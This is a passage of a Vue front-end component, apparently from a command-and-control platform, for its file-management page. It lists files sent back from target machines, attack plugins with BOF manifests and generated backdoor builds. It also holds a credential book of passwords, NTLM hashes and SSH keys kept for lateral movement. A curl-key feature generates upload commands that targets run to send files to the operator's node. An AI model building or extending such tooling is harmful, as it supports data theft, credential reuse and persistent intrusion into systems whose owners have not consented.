<template>
  <div class="page page-fill">
    <div class="page-head">
      <div>
        <div class="page-title"><span class="bar" />文件管理</div>
        <div class="page-desc">
          文件管理节点按桶组织对象：回传文件、文件存储、插件与后门产物；字节流凭证直连文件管理节点，不经过 master
        </div>
      </div>
      <div class="toolbar">
        <!-- 文件管理节点是三个页签的共同上下文：对象分区、临时上传凭证与凭据本都按节点持有 -->
        <div class="ctx-field">
          <span class="ctx-label">文件管理节点</span>
          <node-select
            v-model="workerId"
            kind="file"
            placeholder="请选择文件管理节点"
            style="width: 220px"
            @change="onWorkerChange"
          />
        </div>
        <el-button size="small" icon="el-icon-refresh" @click="refreshCurrent">刷新</el-button>
      </div>
    </div>

    <el-tabs v-model="activeTab" class="file-tabs fill-tabs">
      <!-- 文件对象 -->
      <el-tab-pane label="文件对象" name="objects" class="file-pane objects-pane">
        <!-- 分区与操作 -->
        <div class="panel">
          <div class="panel-body bar-row">
            <el-radio-group v-model="bucket" size="small" @change="onBucketChange">
              <el-radio-button value="sync">回传文件</el-radio-button>
              <el-radio-button value="file">文件存储</el-radio-button>
              <el-radio-button value="plugin">插件</el-radio-button>
              <el-radio-button value="trojan">后门产物</el-radio-button>
            </el-radio-group>

            <div class="flex-1" />
            <el-select
              v-if="bucket === 'plugin'"
              v-model="pluginCategory"
              size="small"
              style="width: 170px"
              @change="onPluginCategoryChange"
            >
              <el-option :label="'全部分类 (' + pluginList.length + ')'" value="all" />
              <el-option
                v-for="c in pluginCategories"
                :key="c.id"
                :label="c.label + ' (' + pluginCategoryCount(c.id) + ')'"
                :value="c.id"
              />
            </el-select>
            <el-input
              v-model="keyword"
              size="small"
              placeholder="按名称过滤"
              prefix-icon="el-icon-search"
              style="width: 190px"
              clearable
            />
            <el-button size="small" icon="el-icon-download" :disabled="!selection.length" @click="batchDownload">
              批量下载({{ selection.length }})
            </el-button>
            <el-button
              size="small"
              type="danger"
              plain
              icon="el-icon-delete"
              :disabled="!selection.length || !canDanger"
              :loading="batchDeleting"
              @click="batchRemove"
            >
              批量删除({{ selection.length }})
            </el-button>
            <el-upload
              v-if="bucket === 'plugin' && canDanger"
              action="#"
              :show-file-list="false"
              :http-request="doUploadPlugin"
              :disabled="!workerId"
            >
              <el-button size="small" type="primary" icon="el-icon-upload2" :disabled="!workerId" title="插件分类由包内 config.json 的 category 声明">上传插件包</el-button>
            </el-upload>
            <el-upload
              v-if="bucket === 'file'"
              action="#"
              :show-file-list="false"
              :http-request="doUploadFile"
              :disabled="!workerId"
            >
              <el-button size="small" type="primary" icon="el-icon-upload2" :disabled="!workerId">上传文件</el-button>
            </el-upload>
          </div>
        </div>

        <div class="grid grid-12 file-grid">
          <!-- 列表 -->
          <div class="span-8 file-main">
            <div class="panel fill-panel">
              <div class="panel-head">
                <div class="panel-title"><span class="dot" />{{ bucketLabel }}</div>
                <span class="text-3" style="font-size: 12px">
                  共 {{ filtered.length }} 项<span v-if="sizeSummary"> · {{ sizeSummary }}</span>
                </span>
              </div>

              <div class="fill-table">
                <el-table
                  :key="tableKey"
                  v-loading="loading"
                  :data="paged"
                  size="small"
                  height="100%"
                  empty-text=" "
                  style="width: 100%"
                  row-key="id"
                  @selection-change="(v) => (selection = v)"
                >
                  <el-table-column type="selection" width="42" />

                  <el-table-column v-if="bucket === 'plugin'" label="插件名" :min-width="isMobile ? 150 : 170">
                    <template #default="{ row }">
                      <div class="plugin-name">
                        <span class="mono text-primary">{{ row.name }}</span>
                        <span class="text-3 ellipsis" style="font-size: 11px">{{ row.descript || '-' }}</span>
                      </div>
                    </template>
                  </el-table-column>
                  <el-table-column v-if="bucket === 'plugin'" label="分类" :width="isMobile ? 92 : 110">
                    <template #default="{ row }">
                      <el-tag size="small" effect="plain" :style="pluginCategoryTagStyle(row.category)">
                        {{ pluginCategoryLabelOf(row) }}
                      </el-tag>
                    </template>
                  </el-table-column>
                  <el-table-column v-else label="文件名" :min-width="isMobile ? 140 : 190">
                    <template #default="{ row }"><span class="mono">{{ row.name }}</span></template>
                  </el-table-column>

                  <template v-if="bucket === 'sync'">
                    <el-table-column label="大小" :width="isMobile ? 84 : 100">
                      <template #default="{ row }"><span class="mono text-3">{{ row.sizeText }}</span></template>
                    </el-table-column>
                    <el-table-column v-if="!isMobile" label="回传时间" width="172">
                      <template #default="{ row }"><span class="mono text-3">{{ row.timeText }}</span></template>
                    </el-table-column>
                  </template>

                  <template v-if="bucket === 'file'">
                    <el-table-column label="大小" :width="isMobile ? 84 : 100">
                      <template #default="{ row }"><span class="mono text-3">{{ row.sizeText }}</span></template>
                    </el-table-column>
                    <el-table-column v-if="!isMobile" label="上传者" width="110">
                      <template #default="{ row }"><span class="mono">{{ row.user || '-' }}</span></template>
                    </el-table-column>
                    <el-table-column v-if="!isMobile" label="上传时间" width="170">
                      <template #default="{ row }"><span class="mono text-3">{{ row.timeText }}</span></template>
                    </el-table-column>
                  </template>

                  <template v-if="bucket === 'plugin'">
                    <el-table-column v-if="!isMobile" label="文件" min-width="150">
                      <template #default="{ row }"><span class="mono text-3">{{ row.filename || '-' }}</span></template>
                    </el-table-column>
                    <el-table-column v-if="!isMobile" label="类型 / 执行器" width="130">
                      <template #default="{ row }"><span class="mono text-3">{{ row.filetype || '-' }} / {{ row.executor || '-' }}</span></template>
                    </el-table-column>
                    <el-table-column v-if="!isMobile" label="BOF 清单" width="150">
                      <template #default="{ row }">
                        <span v-if="row.isBof" class="mono text-3">{{ row.arch }} · {{ row.entry }} · {{ row.argCount }} 参数</span>
                        <span v-else class="text-3">-</span>
                      </template>
                    </el-table-column>
                    <el-table-column v-if="!isMobile" label="版本" width="80">
                      <template #default="{ row }"><span class="mono text-3">{{ row.version || '-' }}</span></template>
                    </el-table-column>
                    <el-table-column v-if="!isMobile" label="登记时间" width="160">
                      <template #default="{ row }"><span class="mono text-3">{{ row.timeText }}</span></template>
                    </el-table-column>
                  </template>

                  <template v-if="bucket === 'trojan'">
                    <el-table-column label="架构" width="90">
                      <template #default="{ row }"><el-tag size="small" type="success">{{ row.arch || '-' }}</el-tag></template>
                    </el-table-column>
                    <el-table-column v-if="!isMobile" label="提交用户" width="100">
                      <template #default="{ row }"><span class="mono">{{ row.user || '-' }}</span></template>
                    </el-table-column>
                    <el-table-column v-if="!isMobile" label="大小" width="90">
                      <template #default="{ row }"><span class="mono text-3">{{ row.sizeText }}</span></template>
                    </el-table-column>
                    <el-table-column v-if="!isMobile" label="生成时间" width="170">
                      <template #default="{ row }"><span class="mono text-3">{{ row.timeText }}</span></template>
                    </el-table-column>
                  </template>

                  <el-table-column label="操作" :width="isMobile ? 92 : 110" :fixed="isMobile ? false : 'right'">
                    <template #default="{ row }">
                      <el-button link size="small" :disabled="!canDownload" @click="download(row)">下载</el-button>
                      <el-button link size="small" class="text-danger" :disabled="!canDanger" @click="remove(row)">删除</el-button>
                    </template>
                  </el-table-column>

                  <template #empty>
                    <div class="empty-tip">
                      <el-icon><FolderOpened /></el-icon>
                      <span>{{ keyword ? '没有匹配的文件' : '该分区暂无数据' }}</span>
                    </div>
                  </template>
                </el-table>
              </div>
              <div v-if="filtered.length > pageSize" class="pager">
                <el-pagination
                  background
                  size="small"
                  layout="total, sizes, prev, pager, next"
                  :total="filtered.length"
                  :page-sizes="[20, 50, 100, 200]"
                  v-model:current-page="page"
                  v-model:page-size="pageSize"
                />
              </div>
            </div>
          </div>

          <!-- 侧栏 -->
          <div class="span-4 file-side">
            <div class="panel side-panel">
              <div class="panel-head">
                <div class="panel-title"><span class="dot" />节点信息</div>
              </div>
              <div class="panel-body">
                <dl v-if="worker" class="dl">
                  <dt>节点名称</dt><dd>{{ worker.name }}</dd>
                  <dt>拨号地址</dt><dd class="mono">{{ worker.addr }}</dd>
                  <dt>规范 / 版本</dt><dd class="mono">{{ worker.spec || '-' }} / {{ worker.version || '-' }}</dd>
                  <dt>状态</dt>
                  <dd>
                    <el-tag size="small" :type="worker.online ? 'success' : 'info'">{{ worker.online ? '在线' : '离线' }}</el-tag>
                  </dd>
                  <dt>操作员面</dt><dd class="mono">{{ worker.publicAddrApi || '-' }}</dd>
                  <dt>数据面</dt><dd class="mono">{{ worker.publicAddrBeacon || '-' }}</dd>
                  <dt>备注</dt><dd>{{ worker.remark || '-' }}</dd>
                </dl>
                <div v-else class="text-3" style="font-size: 12.5px">请选择文件管理节点</div>
              </div>
            </div>

            <div class="panel side-panel">
              <div class="panel-head">
                <div class="panel-title"><span class="dot" />存储占用</div>
              </div>
              <div class="panel-body">
                <div class="store-row">
                  <span class="s-label">分区总量</span>
                  <span class="mono s-val">{{ formatSize(totalBytes) }}</span>
                </div>
                <div v-for="b in buckets" :key="b.bucket" class="bucket-row">
                  <span class="s-label mono">{{ b.bucket }}</span>
                  <span class="mono s-val">{{ b.count }} 个 · {{ formatSize(b.bytes) }}</span>
                </div>
                <div v-if="!buckets.length" class="text-3" style="font-size: 12px">暂无分区数据（可先对节点执行探活）</div>
                <div class="hr" />
                <div class="store-row">
                  <span class="s-label">节点磁盘</span>
                  <span class="mono s-val">{{ diskText }}</span>
                </div>
              </div>
            </div>

            <div class="panel side-panel">
              <div class="panel-head">
                <div class="panel-title"><span class="dot" />本次操作</div>
              </div>
              <div class="panel-body">
                <div v-for="t in transfers" :key="t.id" class="task">
                  <el-icon :class="t.type === 'upload' ? 'text-info' : 'text-primary'">
                    <component :is="t.type === 'upload' ? 'UploadFilled' : 'Download'" />
                  </el-icon>
                  <div class="flex-1">
                    <div class="t-name mono ellipsis">{{ t.name }}</div>
                    <div class="t-sub mono">{{ t.kind }} · {{ t.sizeText || '-' }}</div>
                  </div>
                  <el-tag size="small" type="success">完成</el-tag>
                </div>
                <div v-if="!transfers.length" class="text-3" style="font-size: 12px">暂无操作记录</div>
              </div>
            </div>
          </div>
        </div>
      </el-tab-pane>

      <!-- curl 临时上传凭证（面向只有 curl 的目标机） -->
      <el-tab-pane label="curl 上传凭证" name="curl" lazy class="file-pane solo-pane">
        <div class="panel fill-panel">
          <div class="panel-head">
            <div class="panel-title"><span class="dot" />curl 上传凭证</div>
            <div class="toolbar">
              <span class="text-3" style="font-size: 12px">持有节点：{{ worker ? worker.name : '未选择' }}</span>
              <el-button
                size="small"
                type="primary"
                icon="el-icon-key"
                :disabled="!canOp || !workerId"
                @click="openCurlKeyDialog"
              >申请上传 key</el-button>
            </div>
          </div>
          <div class="panel-body">
            <div class="hint">
              给「只有 curl 的目标机」申请一把一次性凭证：一把凭证只能上传一次，用完即失效；同时存活上限 50 把，超出自动覆盖最早的一把。
              凭证本体只在申请时回显一次，这里只列标识、申请人、剩余有效期与状态。
            </div>
            <div v-if="curlError" class="curl-error">{{ curlError }}</div>
            <el-table :data="curlKeys" size="small" style="width: 100%" empty-text="暂无临时上传凭证">
              <el-table-column label="凭证标识" :min-width="isMobile ? 170 : 220" show-overflow-tooltip>
                <template #default="{ row }"><span class="mono text-primary">{{ row.key_id }}</span></template>
              </el-table-column>
              <el-table-column label="申请人" :width="isMobile ? 110 : 140">
                <template #default="{ row }"><span class="mono">{{ row.username || '-' }}</span></template>
              </el-table-column>
              <el-table-column label="剩余有效期" :width="isMobile ? 120 : 150">
                <template #default="{ row }"><span class="mono text-3">{{ curlExpireText(row.expires) }}</span></template>
              </el-table-column>
              <el-table-column label="状态" width="90">
                <template #default="{ row }">
                  <el-tag size="small" :type="curlStateMeta(row.state).color">{{ curlStateMeta(row.state).label }}</el-tag>
                </template>
              </el-table-column>
              <el-table-column label="操作" :width="isMobile ? 80 : 100" :fixed="isMobile ? false : 'right'">
                <template #default="{ row }">
                  <el-button
                    link
                    size="small"
                    class="text-danger"
                    :disabled="!canOp || row.state !== 'active'"
                    @click="revokeCurl(row)"
                  >撤销</el-button>
                </template>
              </el-table-column>
            </el-table>
          </div>
        </div>
      </el-tab-pane>

      <!-- 凭据本（平台级凭据资产，持有方是本节点） -->
      <el-tab-pane label="凭据本" name="cred" lazy class="file-pane solo-pane">
        <div class="panel fill-panel">
          <div class="panel-head">
            <div class="panel-title"><span class="dot" />凭据本</div>
            <div class="toolbar">
              <span class="text-3" style="font-size: 12px">持有节点：{{ worker ? worker.name : '未选择' }}</span>
              <el-input
                v-model="credKeyword"
                size="small"
                placeholder="按用户名过滤"
                prefix-icon="el-icon-search"
                style="width: 190px"
                clearable
              />
              <el-button
                size="small"
                type="danger"
                plain
                icon="el-icon-delete"
                :disabled="!credSelection.length || !canCredDanger"
                :loading="credBatchDeleting"
                @click="batchRemoveCredentials"
              >
                批量删除({{ credSelection.length }})
              </el-button>
              <el-button
                size="small"
                type="primary"
                icon="el-icon-key"
                :disabled="!canCredOp || !workerId"
                @click="openCredentialDialog()"
              >新增凭据</el-button>
            </div>
          </div>
          <div class="panel-body">
            <div class="hint">
              凭据密文只存本节点（cred 分区），列表只列元数据；点「明文」按需取回一次（页面不缓存，刷新即失效）。横向投递可按 id 引用这里的条目——凭据不绑定监听器，各监听器通用。
            </div>
            <div v-if="credError" class="curl-error">{{ credError }}</div>
            <el-table
              :data="filteredCredentials"
              row-key="id"
              size="small"
              style="width: 100%"
              empty-text="暂无凭据"
              @selection-change="(v) => (credSelection = v)"
            >
              <el-table-column type="selection" width="42" />
              <el-table-column label="用户名" :min-width="isMobile ? 130 : 170">
                <template #default="{ row }"><span class="mono">{{ row.username || '-' }}</span></template>
              </el-table-column>
              <el-table-column label="类型" width="100">
                <template #default="{ row }">
                  <el-tag size="small" :type="credKindMeta(row.kind).color">{{ credKindMeta(row.kind).label }}</el-tag>
                </template>
              </el-table-column>
              <el-table-column label="凭据材料" :min-width="isMobile ? 150 : 210">
                <template #default="{ row }">
                  <div v-if="credSecrets[row.id]" class="cred-secret">
                    <span class="mono secret-text">{{ credSecrets[row.id] }}</span>
                    <div class="cred-secret-ops">
                      <el-button link size="small" @click="copyCredSecret(row)">复制</el-button>
                      <el-button link size="small" @click="toggleCredentialSecret(row)">隐藏</el-button>
                    </div>
                  </div>
                  <el-button
                    v-else
                    link
                    size="small"
                    icon="el-icon-key"
                    :disabled="!canCredDanger"
                    @click="toggleCredentialSecret(row)"
                  >明文</el-button>
                </template>
              </el-table-column>
              <el-table-column v-if="!isMobile" label="备注" min-width="130">
                <template #default="{ row }"><span class="text-3">{{ row.remark || '-' }}</span></template>
              </el-table-column>
              <el-table-column v-if="!isMobile" label="使用次数" width="90">
                <template #default="{ row }"><span class="mono text-3">{{ row.use_count || 0 }}</span></template>
              </el-table-column>
              <el-table-column v-if="!isMobile" label="最近使用" width="170">
                <template #default="{ row }"><span class="mono text-3">{{ credTimeText(row.last_used_at) }}</span></template>
              </el-table-column>
              <el-table-column v-if="!isMobile" label="创建人" width="100">
                <template #default="{ row }"><span class="mono text-3">{{ row.created_by || '-' }}</span></template>
              </el-table-column>
              <el-table-column label="操作" :width="isMobile ? 92 : 110" :fixed="isMobile ? false : 'right'">
                <template #default="{ row }">
                  <el-button link size="small" :disabled="!canCredOp" @click="editCredential(row)">替换</el-button>
                  <el-button link size="small" class="text-danger" :disabled="!canCredDanger" @click="removeCredential(row)">删除</el-button>
                </template>
              </el-table-column>
            </el-table>
          </div>
        </div>
      </el-tab-pane>
    </el-tabs>

    <!-- 新增/替换凭据 -->
    <el-dialog :title="credForm.id ? '替换凭据' : '新增凭据'" v-model="credDialog" width="520px" :append-to-body="true">
      <el-form label-width="90px">
        <el-form-item label="用户名">
          <el-input v-model="credForm.username" size="small" placeholder="含域前缀，如 DOMAIN\user" />
        </el-form-item>
        <el-form-item label="类型">
          <el-select v-model="credForm.kind" size="small" style="width: 100%">
            <el-option value="pw" label="口令（用户名 + 口令）" />
            <el-option value="hash" label="哈希（NTLM 等）" />
            <el-option value="sshkey" label="SSH 私钥（PEM）" />
          </el-select>
        </el-form-item>
        <el-form-item :label="credForm.kind === 'sshkey' ? '私钥' : '凭据材料'">
          <el-input
            v-if="credForm.kind === 'sshkey'"
            v-model="credForm.secret"
            type="textarea"
            :rows="8"
            placeholder="-----BEGIN OPENSSH PRIVATE KEY-----"
          />
          <el-input v-else v-model="credForm.secret" type="textarea" :rows="3" placeholder="明文，保存后按需回显" />
        </el-form-item>
        <el-form-item label="备注">
          <el-input v-model="credForm.remark" size="small" maxlength="128" placeholder="可选" />
        </el-form-item>
        <div class="hint">
          明文只在这次提交里出现一次：保存后列表仍只显示元数据，需要时点「明文」按需取回。
        </div>
      </el-form>
      <template #footer><div>
        <el-button size="small" @click="credDialog = false">取消</el-button>
        <el-button size="small" type="primary" :loading="credSaving" @click="submitCredential">保存</el-button>
      </div></template>
    </el-dialog>

    <!-- 申请临时上传凭证 -->
    <el-dialog title="申请临时上传凭证" v-model="curlKeyDialog" width="460px" :append-to-body="true">
      <el-form label-width="80px">
        <el-form-item label="有效期">
          <el-input-number
            v-model="curlKeyForm.ttl"
            :min="0"
            :max="3600"
            :step="60"
            size="small"
            controls-position="right"
          />
          <span class="hint">秒（60-3600，填 0 取节点配置的缺省值）</span>
        </el-form-item>
        <el-form-item label="文件名">
          <el-input v-model="curlKeyForm.name" size="small" maxlength="64" placeholder="可选，写进 curl 命令的 name 参数" />
        </el-form-item>
        <div class="hint">
          凭证只显示一次：关闭弹窗后无法再取回。一把凭证只能上传一次，用完即失效。
        </div>
      </el-form>
      <template #footer><div>
        <el-button size="small" @click="curlKeyDialog = false">取消</el-button>
        <el-button size="small" type="primary" :loading="curlKeySaving" @click="submitCurlKey">申请</el-button>
      </div></template>
    </el-dialog>

    <!-- 一次性回显 -->
    <el-dialog title="临时上传凭证已生成" v-model="curlKeyResultDialog" width="640px" :append-to-body="true" :close-on-click-modal="false" @close="clearCurlResult">
      <div class="warn-box">请立即复制。凭证只显示这一次，关闭后无法再次查看；一把凭证只能上传一次，用完即失效。</div>
      <div class="key-show mono">{{ createdCurl.credential }}</div>
      <div class="hint">在目标机上执行下面的命令即可把文件推到本节点，文件会出现在「回传文件」分区：</div>
      <pre v-for="(cmd, i) in curlCommands" :key="i" class="code">{{ cmd }}</pre>
      <template #footer><div>
        <el-button size="small" type="primary" icon="el-icon-document-copy" @click="copyCurlCommand">复制命令</el-button>
        <el-button size="small" @click="curlKeyResultDialog = false">我已保存</el-button>
      </div></template>
    </el-dialog>
  </div>
</template>

<script>
import NodeSelect from '@/components/NodeSelect.vue'
import responsive from '@/mixins/responsive'
import { listSync, listFiles, listPlugins, listTrojans, deleteSync, deleteFile, deletePlugin, deleteTrojan, download, uploadPlugin, uploadStoredFile, createCurlKey, listCurlKeys, revokeCurlKey, listCredentials, getCredentialSecret, saveCredential, deleteCredential, listPluginCategories } from '@/api/files'
import { formatSize, copyText } from '@/utils/format'
import { settleBatch, batchOutcomeText } from '@/utils/batch'
import { resolvePluginCategories, pluginCategoryMeta, normalizePluginCategory } from '@/utils/pluginCategory'

const BUCKET_LABELS = { sync: '回传文件', file: '文件存储', plugin: '插件', trojan: '后门产物' }

/** 凭据类型的展示口径。 */
const CRED_KIND_META = {
  pw: { label: '口令', color: 'success' },
  hash: { label: '哈希', color: 'warning' },
  sshkey: { label: 'SSH 私钥', color: 'info' }
}

export default {
  name: 'FileManage',
  components: { NodeSelect },
  mixins: [responsive],
  data() {
    return {
      activeTab: 'objects',
      loading: false,
      workerId: '',
      bucket: 'sync',
      keyword: '',
      selection: [],
      batchDeleting: false,
      // 对象列表分页：四个分区都可能是上千条（回传文件尤其），只渲染当前页
      page: 1,
      pageSize: 50,
      // 请求序号：切换节点/分区后旧响应必须丢弃，避免旧节点的列表显示在新节点下
      reqSeq: 0,
      curlSeq: 0,
      credSeq: 0,
      syncList: [],
      fileList: [],
      pluginList: [],
      // 插件分类：目录来自 master（SDK 权威目录），筛选只影响当前列表展示。
      pluginCategories: resolvePluginCategories(),
      pluginCategory: 'all',
      trojanList: [],
      transfers: [],
      // 临时上传凭证（面向只有 curl 的目标机）
      curlKeys: [],
      curlError: '',
      curlKeyDialog: false,
      curlKeySaving: false,
      curlKeyResultDialog: false,
      curlKeyForm: { ttl: 600, name: '' },
      createdCurl: {},
      // 凭据本（平台级凭据资产，持有方是本文件节点）
      credentials: [],
      credKeyword: '',
      credError: '',
      credSelection: [],
      credBatchDeleting: false,
      credDialog: false,
      credSaving: false,
      // 已按需取回的明文：按凭据 id 存，刷新列表即清空（明文不留存）
      credSecrets: {},
      credForm: { id: '', username: '', kind: 'pw', secret: '', remark: '' }
    }
  },
  computed: {
    worker() {
      return this.$store.getters.workerById(this.workerId)
    },
    // 危险操作档：删除文件元数据、上传插件包
    canDanger() {
      return this.$store.getters.hasPerm('file:danger')
    },
    /**
     * 下载权限按分区区分：
     *   - 后门产物分区：直传凭证要后门生成器的危险操作档；
     *   - 其余分区：文件收发（操作档）。
     */
    canDownload() {
      if (this.bucket === 'trojan') return this.$store.getters.hasPerm('implant:danger')
      return this.$store.getters.hasPerm('file:op')
    },
    // 临时上传凭证需要文件管理的操作档（文件收发与直传凭证）。
    canOp() {
      return this.$store.getters.hasPerm('file:op')
    },
    /**
     * 凭据本的录入/替换权限。
     *
     * 凭据是横向投递的作战资产（凭据本由文件节点持有，但消费方是 0xB8 投递），
     * 因此沿用主机管理的危险操作档，而不是文件管理的档位。
     */
    canCredOp() {
      return this.$store.getters.hasPerm('host:danger')
    },
    canCredDanger() {
      return this.$store.getters.hasPerm('host:danger')
    },
    /**
     * 目标机可直接执行的上传命令。
     *
     * 第一条把凭证放在 URL 里（最常见）；第二条改用请求头，
     * 让凭证不出现在命令历史与进程参数里。
     */
    curlCommands() {
      const raw = this.createdCurl.upload_url || ''
      const key = this.createdCurl.credential || ''
      if (!raw || !key) return []
      const i = raw.indexOf('?')
      const base = i >= 0 ? raw.slice(0, i) : raw
      const name = (this.curlKeyForm.name || '').trim()
      const nameParam = name ? 'name=' + encodeURIComponent(name) : ''
      const withKey = raw + (nameParam ? '&' + nameParam : '')
      const withoutKey = base + (nameParam ? '?' + nameParam : '')
      return [
        'curl -X POST --data-binary @<文件路径> "' + withKey + '"',
        'curl -X POST -H "X-VB-Curl-Key: ' + key + '" --data-binary @<文件路径> "' + withoutKey + '"'
      ]
    },
    bucketLabel() {
      return BUCKET_LABELS[this.bucket] || this.bucket
    },
    currentList() {
      if (this.bucket === 'plugin') return this.pluginList
      if (this.bucket === 'trojan') return this.trojanList
      if (this.bucket === 'file') return this.fileList
      return this.syncList
    },
    filtered() {
      let list = this.currentList
      if (this.bucket === 'plugin' && this.pluginCategory !== 'all') {
        list = list.filter((f) => normalizePluginCategory(f.category) === this.pluginCategory)
      }
      const k = (this.keyword || '').trim().toLowerCase()
      if (!k) return list
      return list.filter((f) => String(f.name || f.filename || '').toLowerCase().includes(k))
    },
    // 分页切片：大数据量只渲染当前页，避免整表铺开
    paged() {
      const start = (this.page - 1) * this.pageSize
      return this.filtered.slice(start, start + this.pageSize)
    },
    // 分区变化会增删列（插件/后门产物列不同），切换分区或断点时重建表格避免列错位
    tableKey() {
      return `${this.bucket}-${this.isMobile ? 'm' : 'd'}${this.isTablet ? 't' : 'd'}`
    },
    // 凭据本按用户名过滤（与对象分区的名称过滤各用各的关键词框）。
    filteredCredentials() {
      const k = (this.credKeyword || '').trim().toLowerCase()
      if (!k) return this.credentials
      return this.credentials.filter((c) => String(c.username || '').toLowerCase().includes(k))
    },
    buckets() {
      return (this.worker && this.worker.buckets) || []
    },
    totalBytes() {
      return this.buckets.reduce((s, b) => s + (b.bytes || 0), 0)
    },
    diskText() {
      const s = (this.worker && this.worker.system) || {}
      if (!s.disk_total) return '-'
      return Math.round(s.disk_used) + '/' + Math.round(s.disk_total) + 'G'
    },
    sizeSummary() {
      // 插件元数据没有大小字段，标题只显示条数，避免“共 N 项 · N 项”
      if (this.bucket === 'plugin') return ''
      return formatSize(this.filtered.reduce((s, f) => s + (f.size || 0), 0))
    }
  },
  watch: {
    // 过滤条件或每页条数变化后回到第一页，避免停在越界的空页
    keyword() {
      this.selection = []
      this.page = 1
    },
    // 凭据本按用户名过滤：被过滤掉的行不能还留在勾选里，否则批量删除会作用到不可见条目
    credKeyword() {
      this.credSelection = []
    },
    // 翻页后看不见的行不能还留在勾选里，否则批量操作会作用到当前页之外
    page() {
      this.selection = []
    },
    pageSize() {
      this.page = 1
    }
  },
  async created() {
    const b = this.$route.query.bucket
    if (b === 'sync' || b === 'file' || b === 'plugin' || b === 'trojan') this.bucket = b
    else if (b === 'cred') this.activeTab = 'cred'
    await this.$store.dispatch('ensureWorkers')
    this.loadPluginCategories()
    const nodes = this.$store.getters.fileNodes
    if (nodes.length) {
      this.workerId = (nodes.find((n) => n.online) || nodes[0]).id
      this.loadCurrent()
      this.loadCurlKeys()
      this.loadCredentials()
    }
  },
  methods: {
    /** 拉取插件分类目录；旧后端没有该接口时用内置目录兜底。 */
    async loadPluginCategories() {
      try {
        const list = await listPluginCategories()
        this.pluginCategories = resolvePluginCategories(list)
      } catch (e) {
        this.pluginCategories = resolvePluginCategories()
      }
    },
    pluginCategoryLabelOf(row) {
      return (row && row.categoryLabel) || pluginCategoryMeta(row && row.category, this.pluginCategories).label
    },
    pluginCategoryTagStyle(category) {
      const meta = pluginCategoryMeta(category, this.pluginCategories)
      return {
        color: meta.color,
        borderColor: meta.color + '66',
        background: meta.color + '14'
      }
    },
    pluginCategoryCount(id) {
      return this.pluginList.filter((p) => normalizePluginCategory(p.category) === id).length
    },
    onPluginCategoryChange() {
      this.selection = []
      this.page = 1
    },
    /** 切换分区：清空选择、回到第一页，再拉取对应分区。 */
    onBucketChange() {
      this.selection = []
      this.page = 1
      this.loadCurrent()
    },
    async loadCurrent() {
      if (!this.workerId) return
      const seq = ++this.reqSeq
      const bucket = this.bucket
      // 切换分区/节点后先清空选择与目标列表，避免旧分区的选中项参与批量操作，
      // 也避免请求失败时把上一个分区的数据展示成当前分区。
      this.selection = []
      if (bucket === 'sync') this.syncList = []
      else if (bucket === 'file') this.fileList = []
      else if (bucket === 'plugin') this.pluginList = []
      else this.trojanList = []
      this.loading = true
      try {
        if (bucket === 'sync') {
          const list = await listSync(this.workerId)
          if (seq === this.reqSeq) this.syncList = list
        } else if (bucket === 'file') {
          const list = await listFiles(this.workerId)
          if (seq === this.reqSeq) this.fileList = list
        } else if (bucket === 'plugin') {
          const list = await listPlugins(this.workerId)
          if (seq === this.reqSeq) this.pluginList = list
        } else {
          const list = await listTrojans(this.workerId)
          if (seq === this.reqSeq) this.trojanList = list
        }
      } catch (e) {
        /* 请求层已提示：保留已清空的列表，避免把别的分区/节点数据当成本次结果 */
      } finally {
        if (seq === this.reqSeq) {
          this.loading = false
          this.clampPage()
        }
      }
    },
    /** 删除/刷新后当前页可能越界：回退到最后一页，避免表格空白。 */
    clampPage() {
      const pages = Math.max(1, Math.ceil(this.filtered.length / this.pageSize))
      if (this.page > pages) this.page = pages
    },
    /** 页头刷新按钮：按当前页签刷新对应数据。 */
    refreshCurrent() {
      if (this.activeTab === 'curl') this.loadCurlKeys()
      else if (this.activeTab === 'cred') this.loadCredentials()
      else this.loadCurrent()
    },
    onWorkerChange() {
      this.syncList = []
      this.fileList = []
      this.pluginList = []
      this.pluginCategory = 'all'
      this.trojanList = []
      this.credentials = []
      this.credSelection = []
      this.curlKeys = []
      this.transfers = []
      this.selection = []
      this.page = 1
      this.loadCurrent()
      this.loadCurlKeys()
      this.loadCredentials()
    },
    async download(row) {
      try {
        await download(this.bucket, row.downloadKey || row.id, row.name, this.workerId)
        this.transfers.unshift({
          id: Date.now() + row.id,
          type: 'download',
          kind: this.bucketLabel,
          name: row.name,
          sizeText: row.sizeText
        })
        this.$message({ message: '文件已开始下载', type: 'success' })
      } catch (e) {
        /* 直连下载失败已由 api/files.js 提示 */
      }
    },
    async batchDownload() {
      const rows = this.canDownload ? this.selection : []
      if (!rows.length) {
        this.$message({ message: '没有可下载的选中文件', type: 'warning' })
        return
      }
      let failed = 0
      for (const row of rows) {
        try {
          await download(this.bucket, row.downloadKey || row.id, row.name, this.workerId)
          this.transfers.unshift({
            id: Date.now() + row.id,
            type: 'download',
            kind: this.bucketLabel,
            name: row.name,
            sizeText: row.sizeText
          })
        } catch (e) {
          // 单个失败不中断其余文件
          failed++
        }
      }
      const done = rows.length - failed
      this.$message({
        message: failed ? `已提交 ${done} 个下载，${failed} 个失败` : `已提交 ${done} 个下载`,
        type: failed ? 'warning' : 'success'
      })
    },
    /** 按分区调用对应的单条删除接口。 */
    deleteRow(row, bucket, workerId) {
      if (bucket === 'sync') return deleteSync(row.id, workerId)
      if (bucket === 'file') return deleteFile(row.id, workerId)
      if (bucket === 'plugin') return deletePlugin(row.id, workerId)
      return deleteTrojan(row.id, workerId)
    },
    /** 批量删除选中项：沿用各分区既有的删除接口，单项失败不中断其余项。 */
    async batchRemove() {
      if (this.batchDeleting) return
      if (!this.canDanger) {
        this.$message({ message: '没有删除文件的权限', type: 'warning' })
        return
      }
      const rows = this.selection.slice()
      if (!rows.length) {
        this.$message({ message: '没有可删除的选中文件', type: 'warning' })
        return
      }
      const bucket = this.bucket
      const workerId = this.workerId
      const label = this.bucketLabel
      try {
        await this.$confirm(
          `确认删除「${label}」中选中的 ${rows.length} 项？该操作会同时删除存储对象，且不可恢复。`,
          '批量删除确认',
          {
            type: 'warning',
            confirmButtonText: '确认删除',
            cancelButtonText: '取消'
          }
        )
      } catch (e) {
        return
      }
      this.batchDeleting = true
      try {
        const outcome = await settleBatch(rows, (row) => this.deleteRow(row, bucket, workerId))
        this.$message({
          message: batchOutcomeText(outcome, { verb: '删除', unit: '项' }),
          type: outcome.failed ? 'warning' : 'success'
        })
      } finally {
        this.batchDeleting = false
      }
      await this.loadCurrent()
    },
    async remove(row) {
      const bucket = this.bucket
      const workerId = this.workerId
      try {
        await this.$confirm(`确认删除「${row.name}」？该操作会同时删除存储对象。`, '删除确认', {
